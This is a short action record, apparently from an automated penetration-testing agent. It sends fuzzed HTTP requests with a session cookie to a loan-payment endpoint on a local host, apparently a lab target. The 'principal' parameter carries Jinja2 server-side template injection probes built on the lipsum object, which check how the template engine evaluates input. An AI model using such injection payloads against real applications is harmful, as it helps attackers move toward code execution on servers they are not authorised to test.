# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg"},"max-requests":4,"query":{"payment":"100","principal":"{{params::row(v1)}}","term":"60"},"url":"http://127.0.0.1:32859/total_loan_payments","variables":{"v1":["{%set u=lipsum|string|last%}{%print((u=='_')|int)%}","{%print(lipsum|string|last|string|list|length)%}","{%set u=lipsum|string|last%}{%print((u=='')|int)%}","{%print(lipsum|string|length)%}"]}},"identifier":"ssti_verify_u_value"}
```

